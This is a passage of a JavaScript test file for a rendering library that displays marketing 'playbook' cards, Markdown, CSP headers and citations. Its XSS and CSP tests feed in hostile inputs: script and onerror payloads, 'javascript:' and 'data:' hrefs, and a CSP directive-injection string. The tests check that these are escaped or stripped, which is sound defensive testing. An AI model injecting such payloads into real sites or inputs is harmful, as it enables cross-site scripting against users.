    exportTeardownHtml(td, { cspImgSrc: "'self' data:" }).includes(expectedSelfMeta),
    true,
  );
  assert.equal(
    renderDashboardHtml(dash, { cspImgSrc: "'self' data:" }).includes(expectedSelfMeta),
    true,
  );
  assert.equal(
    renderSiteResearchHtml(research, { cspImgSrc: "'self' data:" }).includes(expectedSelfMeta),
    true,
  );

  // Directive injection attempt in cspImgSrc cannot break out into new CSP directives
  const injected = exportTeardownHtml(td, { cspImgSrc: "data:; script-src *" });
  assert.equal(injected.includes("script-src *"), false);
  assert.equal(injected.includes(expectedDefaultMeta), true);
});

test("browser entry dist/index.js is browser-safe with zero ssr or node:* imports", () => {
  const distDir = resolve(dirname(fileURLToPath(import.meta.url)), "../dist");
  const indexPath = resolve(distDir, "index.js");
  const indexSource = readFileSync(indexPath, "utf8");

  assert.equal(indexSource.includes("./ssr.js"), false);
  assert.equal(indexSource.includes("node:fs"), false);
  assert.equal("exportTeardownHtml" in browserEntry, false);
  assert.equal("renderTeardownToHtml" in browserEntry, false);

  // Recursively walk all local JS modules reachable from dist/index.js
  const visited = new Set();
  const stack = [indexPath];
  const specifierRe = /(?:from|import)\s+["']([^"']+)["']/g;

  while (stack.length > 0) {
    const file = stack.pop();
    if (visited.has(file)) continue;
    visited.add(file);
    const code = readFileSync(file, "utf8");
    for (const match of code.matchAll(specifierRe)) {
      const spec = match[1];
      assert.equal(spec.startsWith("node:"), false, `Unexpected Node import ${spec} in ${file}`);
      assert.notEqual(spec, "react-dom/server", `Unexpected react-dom/server import in ${file}`);
      assert.equal(spec.endsWith("/ssr.js") || spec === "./ssr.js", false, `Unexpected ssr import in ${file}`);
      if (spec.startsWith(".")) {
        stack.push(resolve(dirname(file), spec));
      }
    }
  }
  assert.ok(visited.size > 10, "should have traversed browser entry module graph");
});

test("rendered Markdown never leaks react-markdown node props onto DOM elements", () => {
  const td = {
    id: "md-props-1",
    site: "acme-tools.example",
    title: "Markdown Node Prop Check",
    chapters: [
      {
        key: "overview",
        title: "Formatting",
        sections: [
          {
            heading: "All Markdown Elements",
            body: [
              "# Heading 1",
              "## Heading 2",
              "### Heading 3",
              "#### Heading 4",
              "",
              "Paragraph with **bold**, *italic*, [external](https://safe.example/doc), and [anchor](#section-1).",
              "",
              "> Quoted insight with **emphasis**.",
              "",
              "- List item one",
              "- List item two",
              "",
              "| Metric | Value |",
              "| --- | ---: |",
              "| Visits | 1.45M |",
              "",
              "```js",
              "console.log('ok');",
              "```",
            ].join("\n"),
          },
        ],
      },
    ],
  };

  const html = renderTeardownToHtml(td);
  assert.equal(html.includes('node="[object Object]"'), false);
  assert.equal(/\snode=/.test(html), false);
  assert.match(html, /href="https:\/\/safe\.example\/doc"/);
  assert.match(html, /href="#section-1"/);
  assert.match(html, /mt-code-wrap/);
  assert.match(html, /<blockquote>/);
  assert.match(html, /<table>/);
});

function buildStructuredPlaybookContent(overrides = {}) {
  return {
    entry_kind: "tactic",
    knowledge_status: "active",
    evidence_level: "L3",
    tags: ["free_tools", "programmatic_seo"],
    conditions: {
      budget: "zero_budget",
      cadence: "one_off",
      team_size: "solo",
      time_to_results: "mid_term",
    },
    thesis:
      "Split one utility into dedicated format-pair landing pages so searchers land directly on the exact tool they typed [R1].",
    at_a_glance: {
      best_for: "Browser-local utilities with clear format pairs",
      skip_if: "Each page needs manual writing or heavy server GPUs",
      cost_note: "$0 infra, 1-2 weeks build",
      time_note: "4-8 weeks",
    },
    why_it_works: [
      "Single-purpose browser tools capture high-intent non-branded queries without competing against broad head terms [R1].",
      "Adding a subtle export link compounds sharing loops [Inference] without blocking first use [Unverified].",
    ],
    flow: [
      { label: "Task query", sub: "Exact format pair" },
      { label: "Free utility", sub: "No login wall" },
      { label: "Result CTA", sub: "Contextual next step" },
    ],
    proof: [
      {
        subject: "fastpdf.example",
        host: "fastpdf.example",
        outcome: "positive",
        metric: "410k visits/mo · 81% search",
        takeaway: "Top 30 converter routes account for 74% of non-branded organic visits [R1].",
        verified_at: "2026-12-02",
        data_sources: ["live_traffic_lookup", "site_research"],
      },
      {
        subject: "thinclone.example",
        host: "thinclone.example",
        outcome: "cautionary",
        metric: "-62% traffic after core update",
        takeaway: "Boilerplate swap pages without distinct presets lost rankings quickly [R1].",
      },
    ],
    comparison_table: {
      caption: "Completion rate by landing format [R1]",
      columns: ["Landing format", "Login wall", "Completion"],
      rows: [
        { cells: ["Gated tool", "Required", "12%"], bar: 24 },
        { cells: ["Browser-local tool", "None", "51%"], bar: 100 },
      ],
    },
    watch_outs: [
      {
        title: "Thin duplicates fail to rank",
        detail: "Swapping only the H1 across 200 URLs triggers index bloat; each route needs real sample presets [R1].",
      },
      {
        title: "Survivorship bias in viral case threads",
        detail: "Public success stories often start on aged domains with years of authority [R1].",
      },
    ],
    first_test: {
      experiment: "Launch 5 focused converter routes for 14 days [Inference].",
      pass_signal: "300+ non-branded impressions and 15% tool completion rate.",
      kill_criteria: "Zero impressions after 28 days or bounce rate above 85%.",
    },
    how_to: {
      prerequisites: "Keyword demand export for 30 long-tail utility pairs and client-side WASM runtime [R1].",
      steps: [
        {
          title: "Ship 20 high-intent routes",
          detail: "Build static client-side pages with distinct tool copy [R1].",
        },
        {
          title: "Instrument first-use completion",
          detail: "Track completion rate and return visits per route [Inference].",
        },
      ],
      examples: [
        {
          kind: "compare",
          label: "Page headline framing",
          bad: "Free Online File Converter Tool for Everyone",
          good: "Convert HEIC to PNG in Your Browser (No Upload)",
          why: "Names the exact format pair and answers the privacy objection up front.",
        },
        {
          kind: "snippet",
          label: "Minimal route metadata template",
          style: "code",
          text: "<title>Convert {from} to {to} Free in Browser</title>",
        },
      ],
      checks: [
        {
          what: "Indexation and unique value check",
          verify: "Inspect Search Console coverage on the first 20 routes; at least 80% indexed within 21 days [R1].",
        },
      ],
    },
    sources: [
      {
        ref: "R1",
        title: "Converter Studio Growth Analysis",
        author: "Editorial Team",
        url: "https://safe-source.example/converter-analysis",
        publisher: "Growth Archive",
        evidence_level: "L3",
        origin: "observed_external",
        published_at: "2026-10-15",
        verified_at: "2026-12-01",
        excerpt: "Top 30 converter routes account for 74% of non-branded organic visits.",
        note: "Domain already had 3-year age before scaling pages.",
      },
    ],
    my_runs: [
      {
        date: "2026-12-04",
        project: "PDFKit",
        outcome: "positive",
        summary: "First 5 converter pages hit 420 impressions and 19% completion in week two [R1].",
      },
    ],
    conflicts: [],
    related: [{ id: "pb_free_tools_v1", why: "Upstream reference tactic forked for local testing." }],
    history: [
      { at: "2026-12-01", action: "NEW", summary: "Distilled structured tactic from case data." },
      { at: "2026-12-05", action: "REINFORCE", summary: "Added live traffic verification." },
    ],
    notes: "Monitor indexation weekly during the first month [R1].",
    ...overrides,
  };
}

test("PlaybookCardView renders editorial v3 layout, conditions strip, fit split, optional flow & comparison_table, watch-outs before how-to, tailored first test, tear-out examples, and quiet footnotes", () => {
  const structuredContent = buildStructuredPlaybookContent();
  const sampleSummary = {
    id: "pb_sample_tools",
    slug: "free-tool-pages",
    title: "Single-Purpose Free Tool Pages",
    summary: "Capture high-intent non-branded search with fast browser-local utilities.",
    version: 2,
    source: "official",
    href: "/playbooks/free-tool-pages",
    entryKind: "tactic",
    knowledgeStatus: "active",
    evidenceLevel: "L3",
    tags: [
      { key: "free_tools", label: "Free tools", groupId: "acquisition" },
      { key: "programmatic_seo", label: "Programmatic SEO" },
    ],
    conditions: {
      budget: "zero_budget",
      cadence: "one_off",
      team_size: "solo",
      time_to_results: "mid_term",
    },
    risingSitesCount: 7,
    isSample: true,
    stepsCount: 2,
    checksCount: 1,
    examplesCount: 3,
    latestStats: null,
  };

  // List mode with null stats omits stats container cleanly and shows tags, rising sites, conditions, and counts
  const listHtml = renderToString(
    createElement(
      RendererProvider,
      null,
      createElement(PlaybookCardView, {
        mode: "list",
        items: [sampleSummary],
      }),
    ),
  );

  assert.match(listHtml, /qw-pb-item-grid--no-stats/);
  assert.equal(listHtml.includes("qw-pb-item-stats"), false, "null stats must omit stats column");
  assert.equal(listHtml.includes("Cohort stats pending"), false, "must not show empty stats placeholder");
  assert.match(listHtml, /data-sample="true"[^>]*>Free sample/);
  assert.match(listHtml, /data-rising-sites="7"[^>]*>7 rising sites/);
  assert.match(listHtml, /data-tag="free_tools"[^>]*>Free tools/);
  assert.match(listHtml, /data-tag="programmatic_seo"[^>]*>Programmatic SEO/);
  // Tag pills expose their group so a host can theme them; tags without a group omit the attribute
  assert.match(listHtml, /data-tag="free_tools" data-tag-group="acquisition"/);
  assert.equal(/data-tag="programmatic_seo" data-tag-group/.test(listHtml), false);
  assert.match(listHtml, /Zero budget/);
  assert.match(listHtml, /Mid-term/);
  assert.match(listHtml, /Observed/);
  assert.equal(listHtml.includes("L3 Observed"), false);
  assert.match(listHtml, /2 steps/);
  assert.match(listHtml, /1 check/);
  assert.match(listHtml, /3 real examples/);

  // Detail mode with v3 editorial PlaybookContent, conditions strip, fit split, flow, comparison_table, and tailored first-test toggle
  const detailHtml = renderToString(
    createElement(
      RendererProvider,
      null,
      createElement(PlaybookCardView, {
        mode: "detail",
        playbook: sampleSummary,
        detail: {
          content: structuredContent,
          appliesTo: { markets: ["US"], languages: ["en"] },
          examples: [],
        },
        backHref: "/playbooks",
        relatedHref: (id) => `/playbooks/${id}`,
        siteHref: (host) => `/sites/${host}`,
        tailoredFirstTest: {
          projectName: "PDFKit",
          experiment: "Launch 3 PDF-to-Markdown routes tailored for PDFKit users.",
          pass_signal: "150 organic clicks in 14 days.",
          kill_criteria: "Under 15 clicks after 21 days.",
        },
        projectFitSlot: createElement(
          "div",
          { "data-fit-card": "good_fit" },
          "Good fit for your bootstrapped utility project",
        ),
        headerActionsSlot: createElement(
          "button",
          { type: "button", "data-export-btn": "yaml" },
          "Export .yaml",
        ),
      }),
    ),
  );

  assert.match(detailHtml, /data-tag="free_tools" data-tag-group="acquisition"/);
  assert.equal(detailHtml.includes('data-section-kind="cohort-stats"'), false, "null stats must omit cohort stats section");
  assert.equal(detailHtml.includes("qw-pb-prop-list"), false, "editorial v3 must omit database properties panel");
  assert.match(detailHtml, /data-slot="project-fit"[\s\S]*Good fit for your bootstrapped utility project/);
  assert.match(detailHtml, /qw-pb-header-actions-slot[\s\S]*Export \.yaml/);

  // 4 natural sections strictly in order: Why it works -> Before you try -> How to run it -> Sources
  const sWhy = detailHtml.indexOf('data-section-kind="why"');
  const sWatch = detailHtml.indexOf('data-section-kind="watch-outs"');
  const sHow = detailHtml.indexOf('data-section-kind="how-to"');
  const sSrc = detailHtml.indexOf('data-section-kind="sources"');
  assert.ok(sWhy > 0 && sWatch > sWhy && sHow > sWatch && sSrc > sHow, "Watch-outs must precede How-to in editorial order");

  // Header conditions strip, Best for / Skip if split, optional flow & comparison_table, and My Runs strip
  assert.match(detailHtml, /data-section-kind="conditions"[\s\S]*Zero budget[\s\S]*\$0 infra, 1-2 weeks build/);
  assert.match(detailHtml, /data-section-kind="at-a-glance"[\s\S]*data-fit="best-for"[\s\S]*data-fit="skip-if"/);
  assert.match(detailHtml, /data-section-kind="flow"[\s\S]*Task query[\s\S]*Result CTA/);
  assert.match(detailHtml, /data-section-kind="comparison-table"[\s\S]*Browser-local tool[\s\S]*data-bar="100"/);
  assert.match(detailHtml, /data-section-kind="my-runs"[\s\S]*PDFKit/);

  // <= 10 sources hide inline citation pills and numbered footnote badges while stripping [Inference] and keeping [Unverified]
  assert.equal(detailHtml.includes("qw-cite-pill"), false, "playbooks with <= 10 sources must hide inline citation pills");
  assert.equal(detailHtml.includes("[R1]"), false, "hidden inline citation markers must be stripped cleanly");
  assert.equal(detailHtml.includes("qw-pb-fn-num"), false, "playbooks with <= 10 sources must omit numbered footnote badges");
  assert.match(detailHtml, /class="qw-pb-footnotes qw-pb-footnotes--plain"[^>]*data-numbered="false"/);
  assert.match(detailHtml, /class="qw-pb-footnote-item qw-pb-footnote-item--plain"/);
  assert.equal(detailHtml.includes('class="qw-margin"'), false, "single-column playbook card omits repeating right-margin cards");
  assert.equal(detailHtml.includes('class="qw-pb-rail"'), false, "single-column playbook card omits left rail");
  assert.equal(detailHtml.includes('data-attribution="inference"'), false, "[Inference] tokens must be stripped from reader view");
  assert.equal(detailHtml.includes("Show [Inference] markers in text"), false, "reader footer must omit inference toggle");
  assert.match(detailHtml, /data-attribution="unverified"[^>]*>Unverified/);

  // Proof hairline rows with domain links and outcome tones
  assert.match(detailHtml, /data-proof-outcome="positive"[\s\S]*href="\/sites\/fastpdf\.example"/);
  assert.match(detailHtml, /data-proof-outcome="cautionary"[\s\S]*thinclone\.example/);

  // Watch-outs bold run-in lead-ins
  assert.match(detailHtml, /<strong>Thin duplicates fail to rank\.<\/strong>/);

  // Single soft-surface First Test block with Generic vs Tailored segmented toggle
  assert.match(detailHtml, /class="qw-pb-first-test"[^>]*data-first-test-mode="tailored"/);
  assert.match(detailHtml, /data-first-test-tab="generic"[^>]*>Generic/);
  assert.match(detailHtml, /data-first-test-tab="tailored"[^>]*>PDFKit tailored/);
  assert.match(detailHtml, /Launch 3 PDF-to-Markdown routes tailored for PDFKit users/);
  assert.match(detailHtml, /data-ft-row="kill-criteria"[\s\S]*Under 15 clicks after 21 days/);

  // Clean numbered steps, compare/snippet tear-out artifacts, collapsible checks
  assert.match(detailHtml, /class="qw-pb-step-num"[^>]*>01<\/span>[\s\S]*Ship 20 high-intent routes/);
  assert.match(detailHtml, /data-example-kind="compare"[\s\S]*Avoid[\s\S]*Better/);
  assert.match(detailHtml, /data-example-kind="snippet"[\s\S]*Copy/);
  assert.match(detailHtml, /<details class="qw-pb-checks-disclosure" data-subsection="checks">/);

  // Quiet footnotes, related, inline history, top navigation bar
  assert.match(detailHtml, /id="pb-src-R1"/);
  assert.match(detailHtml, /href="https:\/\/safe-source\.example\/converter-analysis"/);
  assert.match(detailHtml, /data-subsection="related"[\s\S]*href="\/playbooks\/pb_free_tools_v1"/);
  assert.match(detailHtml, /<details id="pb-sec-history" class="qw-pb-history-inline" data-subsection="history">/);
  assert.match(detailHtml, /data-action="REINFORCE"/);
  assert.match(detailHtml, /class="qw-pb-top-line"[\s\S]*href="\/playbooks"/);

  // Claim check entry renders inline verdict inside Why it works
  const claimHtml = renderToString(
    createElement(
      RendererProvider,
      null,
      createElement(PlaybookCardView, {
        mode: "detail",
        playbook: { ...sampleSummary, entryKind: "claim_check" },
        detail: {
          content: buildStructuredPlaybookContent({
            entry_kind: "claim_check",
            claim_verdict: {
              statement: "Zero paid ads were used to reach 400k visits [R1].",
              verdict: "partially_supported",
              reasoning: "No search ads observed in libraries, though one launch sponsorship ran early [R1].",
            },
          }),
        },
      }),
    ),
  );
  assert.match(claimHtml, /data-section-kind="claim-verdict"[^>]*data-verdict="partially_supported"/);
  assert.match(claimHtml, /Partially supported/);

  // Localized bracket attribution variants still parse cleanly
  const cjkTagHtml = renderToString(
    createElement(
      RendererProvider,
      null,
      createElement(PlaybookCardView, {
        mode: "detail",
        playbook: {
          id: "pb_cjk_tags",
          slug: "pb-cjk-tags",
          title: "Localized attribution cues",
          summary: "Verifies localized inference and unverified bracket variants render cleanly.",
          source: "local",
        },
        detail: {
          content: buildStructuredPlaybookContent({
            why_it_works: [
              "Localized inference [\u63a8\u65ad] and unverified [\u672a\u6838\u5b9e].",
            ],
          }),
        },
      }),
    ),
  );
  assert.equal(cjkTagHtml.includes('data-attribution="inference"'), false, "localized inference tags must be stripped cleanly");
  assert.equal(cjkTagHtml.includes("[\u63a8\u65ad]"), false);
  assert.match(cjkTagHtml, /data-attribution="unverified"[^>]*>Unverified/);
});

test("PlaybookCardView renders contested conflicts and superseded tombstone banner cleanly", () => {
  const contestedHtml = renderToString(
    createElement(
      RendererProvider,
      null,
      createElement(PlaybookCardView, {
        mode: "detail",
        playbook: {
          id: "pb_contested",
          slug: "pb-contested",
          title: "Gated Free Trial vs Open Playground",
          summary: "Conflicting field results across self-serve developer tools.",
          source: "local",
          knowledgeStatus: "contested",
          tags: [{ key: "onboarding", label: "Onboarding" }],
        },
        detail: {
          content: buildStructuredPlaybookContent({
            knowledge_status: "contested",
            tags: ["onboarding"],
            conflicts: [
              {
                side_a: "No-signup sandbox lifts first-session activation by 40% [R1].",
                side_b: "Email gate doubles 30-day lifecycle recovery in B2B teams [Inference].",
                open_question: "Does hybrid anonymous run plus export-time signup beat both?",
              },
            ],
          }),
        },
      }),
    ),
  );

  assert.match(contestedHtml, /data-knowledge-status="contested"/);
  assert.match(contestedHtml, /data-section-kind="conflicts"/);
  assert.match(contestedHtml, /data-conflict-side="a"[\s\S]*Side A/);
  assert.match(contestedHtml, /data-conflict-side="b"[\s\S]*Side B/);
  assert.match(contestedHtml, /Open question/);
  assert.match(contestedHtml, /hybrid anonymous run/);

  const supersededHtml = renderToString(
    createElement(
      RendererProvider,
      null,
      createElement(PlaybookCardView, {
        mode: "detail",
        playbook: {
          id: "pb_old",
          slug: "pb-old",
          title: "Legacy Directory Mass Submit",
          summary: "Retired broad directory submission checklist.",
          source: "local",
          knowledgeStatus: "superseded",
          primaryPhase: "acquisition",
          categories: ["directories_ecosystems"],
        },
        relatedHref: (id) => `/playbooks/${id}`,
        detail: {
          content: buildStructuredPlaybookContent({
            knowledge_status: "superseded",
            superseded: {
              at: "2026-11-15",
              by: "pb_curated_ecosystems",
              reason: "Replaced by curated marketplace and integration directory playbook [R1].",
            },
          }),
        },
      }),
    ),
  );

  assert.match(supersededHtml, /data-banner-kind="superseded"/);
  assert.match(supersededHtml, /Superseded playbook/);
  assert.match(supersededHtml, /Nov 15, 2026/);
  assert.match(supersededHtml, /href="\/playbooks\/pb_curated_ecosystems"/);
  assert.match(supersededHtml, /Replaced by curated marketplace/);
});

test("PlaybookCardView editorial v2 layout enforces XSS safety, .qw-ui CSS isolation, and zero em-dashes", () => {
  const xss = '<script>alert("xss")</script><img src=x onerror=alert(1)>';
  const html = renderToString(
    createElement(
      RendererProvider,
      null,
      createElement(PlaybookCardView, {
        mode: "detail",
        playbook: {
          id: "pb_xss",
          slug: "pb-xss",
          title: `Safe Title ${xss}`,
          summary: `Summary ${xss}`,
          source: "local",
          knowledgeStatus: "superseded",
          primaryPhase: "activation_revenue",
          categories: ["pricing_paywalls"],
        },
        relatedHref: () => "javascript:alert(9)",
        siteHref: () => "data:text/html,<script>alert(10)</script>",
        detail: {
          content: buildStructuredPlaybookContent({
            knowledge_status: "superseded",
            thesis: `Thesis ${xss} [R1]`,
            why_it_works: [`Mechanism ${xss} [R1]`],
            proof: [
              {
                subject: `evil.example ${xss}`,
                host: "evil.example",
                outcome: "mixed",
                metric: xss,
                takeaway: xss,
              },
            ],
            sources: [
              {
                ref: "R1",
                title: `Untrusted Source ${xss}`,
                author: xss,
                url: "javascript:alert(5)",
                publisher: xss,
                evidence_level: "L4",
                origin: "author_claim",
                published_at: null,
                date_note: xss,
                verified_at: "2026-12-01",
                excerpt: `Excerpt ${xss}`,
                note: xss,
              },
              {
                ref: "R2",
                title: "Safe Source",
                author: "Author",
                url: "https://trusted.example/article",
                publisher: "Trusted",
                evidence_level: "L2",
                origin: "controlled_test",
                published_at: "2026-11-01",
                verified_at: "2026-12-01",
              },
            ],
            superseded: {
              at: "2026-12-01",
              by: "pb_next",
              reason: xss,
            },
            related: [{ id: "pb_next", why: xss }],
          }),
        },
      }),
    ),
  );

  assert.equal(html.includes("<script"), false);
  assert.equal(html.includes("<img"), false);
  assert.equal(/<[^>]*\bonerror\s*=/i.test(html), false);
  assert.equal(html.includes('href="javascript:'), false);
  assert.equal(html.includes('href="data:'), false);
  assert.equal(html.includes('href="vbscript:'), false);
  assert.match(html, /href="https:\/\/trusted\.example\/article"/);

  // Confirm .qw-ui CSS isolation and zero em-dashes across playbook messages
  const wsCss = getWorkspaceCss();
  assert.equal(/:root\b/.test(wsCss), false);
  assert.equal(/\.(?:mt|rq)-[a-z0-9_-]+/i.test(wsCss), false);
  for (const [key, val] of Object.entries(DEFAULT_MESSAGES)) {
    if (!key.startsWith("workspace.playbooks.")) continue;
    assert.equal(val.includes("\u2014"), false, `Playbook message "${key}" must not contain em-dash`);
  }
});

test("PlaybookCardView enforces > 10 source threshold for inline citations, handles grouped [R1, R2, R3], partial malformed YAML fields, and pre-sanitizes unsafe hrefs", () => {
  const buildNumberedSources = (count) =>
    Array.from({ length: count }, (_, idx) => ({
      ...buildStructuredPlaybookContent().sources[0],
      ref: `R${idx + 1}`,
      title: `Independent Study ${idx + 1}`,
      url: `https://safe-source.example/study-${idx + 1}`,
    }));

  // Exact threshold boundary: 10 sources still hides inline pills & footnote numbers and cleans whitespace around stripped refs
  const tenSourceHtml = renderToString(
    createElement(
      RendererProvider,
      null,
      createElement(PlaybookCardView, {
        mode: "detail",
        backHref: "javascript:alert(1)",
        playbook: {
          id: "pb_ten_sources",
          slug: "pb-ten-sources",
          title: "Ten-Source Threshold Boundary",
          summary: "Verifies <= 10 sources stays clean without inline citation numbers.",
          source: "local",
          primaryPhase: "acquisition",
          categories: ["programmatic_seo"],
        },
        detail: {
          content: buildStructuredPlaybookContent({
            thesis: "[R1] Leading citation stripped cleanly [R2] [Unverified].",
            why_it_works: [
              "Three independent sources agree on route density [R1, R2, R3].",
              "Mid-sentence refs [R4] [R5] leave one space and trailing refs leave none [R10]",
              'Quoted "works well [R1]" and curly \u201cworks well [R2]\u201d with brace {ok [R3]} and ellipsis [R4]\u2026',
              'Opening ([R1] details) and see [R2] "next quote" plus multi-space  [R3]  [Unverified] and [R4][R5] text',
              "Claim [Unverified] [R1]. Tail [Unverified] [R2]",
              "Talk [R1 02:08].",
              'He called it "fast" [R1] and cheap, while Users\' [R2] retention rose and opening "[R3] note" stayed tight.',
              'It scales [R1] \u2014 unless churn spikes [R2]\u2014really.',
              '\u4e2d\u6587 [R1] \u540e\u7eed\u3001\u7559\u5b58 [R2]\u3002 [R3] \u65b0\u53e5\u3002\u300c\u8f6c\u5316 [R4]\u300d\u3002"\u6d4b\u8bd5 [R5]"\u3002\u4e2d\u6587 [R6] English.',
            ],
            sources: buildNumberedSources(10),
          }),
          examples: [
            {
              period: "2026-12",
              host: "unsafe-link.example",
              href: "javascript:alert(2)",
              role: "benchmark",
              summary: "Host link must be stripped when href is unsafe.",
            },
          ],
        },
      }),
    ),
  );

  assert.equal(tenSourceHtml.includes("qw-cite-pill"), false, "10 sources must still hide inline citation pills");
  assert.equal(tenSourceHtml.includes("qw-cite-run"), false, "10 sources must still omit grouped citation runs");
  assert.equal(tenSourceHtml.includes("qw-pb-fn-num"), false, "10 sources must omit numbered footnote badges");
  assert.equal(/\[R\d+/.test(tenSourceHtml), false, "10 sources must strip all [R#] tokens cleanly");
  assert.match(tenSourceHtml, /Leading citation stripped cleanly <span class="qw-pb-unverified-mark"/);
  assert.match(tenSourceHtml, /Three independent sources agree on route density\./);
  assert.match(tenSourceHtml, /Mid-sentence refs leave one space and trailing refs leave none<\/p>/);
  assert.match(
    tenSourceHtml,
    /Quoted &quot;works well&quot; and curly \u201cworks well\u201d with brace \{ok\} and ellipsis\u2026/,
  );
  assert.match(
    tenSourceHtml,
    /Opening \(details\) and see &quot;next quote&quot; plus multi-space <span class="qw-pb-unverified-mark"[^>]*>Unverified<\/span> and text/,
  );
  assert.match(
    tenSourceHtml,
    /Claim <span class="qw-pb-unverified-mark"[^>]*>Unverified<\/span>\. Tail <span class="qw-pb-unverified-mark"[^>]*>Unverified<\/span><\/p>/,
  );
  assert.match(tenSourceHtml, /Talk\.<\/p>/);
  assert.match(
    tenSourceHtml,
    /He called it &quot;fast&quot; and cheap, while Users&#x27; retention rose and opening &quot;note&quot; stayed tight\.<\/p>/,
  );
  assert.match(tenSourceHtml, /It scales \u2014 unless churn spikes\u2014really\.<\/p>/);
  assert.match(
    tenSourceHtml,
    /\u4e2d\u6587\u540e\u7eed\u3001\u7559\u5b58\u3002\u65b0\u53e5\u3002\u300c\u8f6c\u5316\u300d\u3002&quot;\u6d4b\u8bd5&quot;\u3002\u4e2d\u6587 English\.<\/p>/,
  );
  assert.match(tenSourceHtml, /class="qw-pb-footnotes qw-pb-footnotes--plain"[^>]*data-numbered="false"/);
  assert.equal(tenSourceHtml.includes("qw-pb-back-link"), false, "unsafe backHref must be omitted");
  assert.equal(
    tenSourceHtml.includes('href="javascript:'),
    false,
    "unsafe example href must never be emitted",
  );

  // Above threshold (> 10 sources, i.e. 11+): inline citation pills, grouped runs, compare.why pills, and numbered footnotes turn on
  const groupedHtml = renderToString(
    createElement(
      RendererProvider,
      null,
      createElement(PlaybookCardView, {
        mode: "detail",
        backHref: "javascript:alert(1)",
        playbook: {
          id: "pb_grouped_cites",
          slug: "pb-grouped-cites",
          title: "Multi-Source Citation Check",
          summary: "Verifies grouped citation rendering above 10 sources.",
          source: "local",
          primaryPhase: "acquisition",
          categories: ["programmatic_seo"],
        },
        detail: {
          content: buildStructuredPlaybookContent({
            why_it_works: [
              "Three independent sources agree on route density [R1, R2, R3].",
              "Eleventh source extends the cohort [R11] and video timestamp [R1 02:08].",
            ],
            how_to: {
              ...buildStructuredPlaybookContent().how_to,
              examples: [
                {
                  kind: "compare",
                  label: "Headline",
                  bad: "Old",
                  good: "New",
                  why: "Backed by long-running evidence [R1].",
                },
              ],
            },
            sources: buildNumberedSources(11),
          }),
          examples: [],
        },
      }),
    ),
  );

  assert.match(groupedHtml, /class="qw-cite-pill"[^>]*data-cite-no="1"[^>]*data-citation-ref="R1"[^>]*>1<\/span>/);
  assert.match(groupedHtml, /class="qw-cite-pill"[^>]*data-cite-no="2"[^>]*data-citation-ref="R2"[^>]*>2<\/span>/);
  assert.match(groupedHtml, /class="qw-cite-pill"[^>]*data-cite-no="3"[^>]*data-citation-ref="R3"[^>]*>3<\/span>/);
  assert.match(groupedHtml, /class="qw-cite-pill"[^>]*data-cite-no="11"[^>]*data-citation-ref="R11"[^>]*>11<\/span>/);
  assert.match(groupedHtml, /class="qw-cite-run"/);
  assert.match(groupedHtml, /qw-pb-compare-why[\s\S]*class="qw-cite-pill"[^>]*data-citation-ref="R1"/);
  assert.match(groupedHtml, /<ol class="qw-pb-footnotes"[^>]*data-numbered="true"/);
  assert.match(groupedHtml, /class="qw-pb-fn-num qw-src-n">11<\/span>/);

  // Partial / hand-edited YAML content missing nested objects/arrays must never throw TypeError
  const partialHtml = renderToString(
    createElement(
      RendererProvider,
      null,
      createElement(PlaybookCardView, {
        mode: "detail",
        playbook: {
          id: "pb_partial",
          slug: "pb-partial",
          title: "Hand-Edited Partial Playbook",
          summary: "Loaded from audit drawer before validation fixes.",
          source: "local",
        },
        detail: {
          content: {
            entry_kind: "tactic",
            knowledge_status: "draft",
            evidence_level: "L4",
            tags: [],
            thesis: "Partial draft thesis.",
            why_it_works: ["Partial note without full nested arrays."],
            proof: [{ subject: "partial.example", outcome: "mixed", takeaway: "Partial proof entry." }],
            watch_outs: [{ title: "Partial warning", detail: undefined }],
            first_test: {
              experiment: undefined,
              pass_signal: undefined,
              kill_criteria: undefined,
            },
            how_to: {
              prerequisites: undefined,
              steps: [{ title: "Rough draft step", detail: undefined }],
              checks: [{ what: "Rough check" }],
            },
            sources: [
              {
                title: "Incomplete YAML Source",
                url: null,
              },
            ],
            claim_verdict: {
              statement: "Partial claim entry.",
              verdict: "insufficient_evidence",
            },
            conflicts: undefined,
            related: undefined,
            history: [{ summary: "Manual edit without date or action." }],
          },
        },
      }),
    ),
  );

  assert.match(partialHtml, /Hand-Edited Partial Playbook/);
  assert.equal(partialHtml.includes("data-tag="), false, "unclassified draft with empty tags omits tag badge");
  assert.match(partialHtml, /Incomplete YAML Source/);
  assert.match(partialHtml, /partial\.example/);
  assert.match(partialHtml, /Partial claim entry/);
  assert.match(partialHtml, /Manual edit without date or action/);

  // 3. Edge-case guards: tailored-only first test hides toggle, private draft with onOpenRevisions omits empty Sources,
  //    offline source shows locator/date_note, compare.why hides [R1] cleanly for <= 10 sources, and lowercase [r1] stays plain text.
  const edgeHtml = renderToString(
    createElement(
      RendererProvider,
      null,
      createElement(PlaybookCardView, {
        mode: "detail",
        onOpenRevisions: () => {},
        tailoredFirstTest: {
          projectName: "   ",
          experiment: "Run a tailored 7-day smoke test [Inference].",
        },
        playbook: {
          id: "pb_edge",
          slug: "pb-edge",
          title: "Edge Guard Check",
          summary: "Summary",
          source: "local",
        },
        detail: {
          content: {
            entry_kind: "tactic",
            knowledge_status: "draft",
            evidence_level: "L3",
            tags: ["content_marketing"],
            thesis: "Check lowercase [r1] stays plain text.",
            why_it_works: ["Internal run note [R1]."],
            watch_outs: [],
            first_test: { experiment: "", pass_signal: "", kill_criteria: "" },
            how_to: {
              steps: [],
              examples: [
                {
                  kind: "compare",
                  label: "Headline",
                  bad: "Old",
                  good: "New",
                  why: "Backed by internal test [R1].",
                },
              ],
            },
            sources: [
              {
                ref: "R1",
                title: "Internal Run Log",
                author: "Owner",
                publisher: "Internal",
                url: null,
                locator: "Project Alpha Q4 log",
                evidence_level: "L3",
                origin: "first_party_internal",
                published_at: null,
                date_note: "Dec 2026 sprint",
                verified_at: "2026-12-10",
              },
            ],
            conflicts: [],
            related: [],
            history: [{ at: "2026-12-10", action: "NEW", summary: "Draft capture." }],
          },
        },
      }),
    ),
  );
  assert.equal(edgeHtml.includes('data-first-test-tab="generic"'), false, "hide toggle when generic first_test is empty");
  assert.match(edgeHtml, /data-first-test-mode="tailored"[\s\S]*Run a tailored 7-day smoke test/);
  assert.match(edgeHtml, /Project Alpha Q4 log/);
  assert.match(edgeHtml, /Dec 2026 sprint/);
  assert.match(edgeHtml, /qw-pb-compare-why">Backed by internal test\.<\/p>/);
  assert.equal(edgeHtml.includes("qw-cite-pill"), false);
  assert.match(edgeHtml, /Check lowercase \[r1\] stays plain text/);
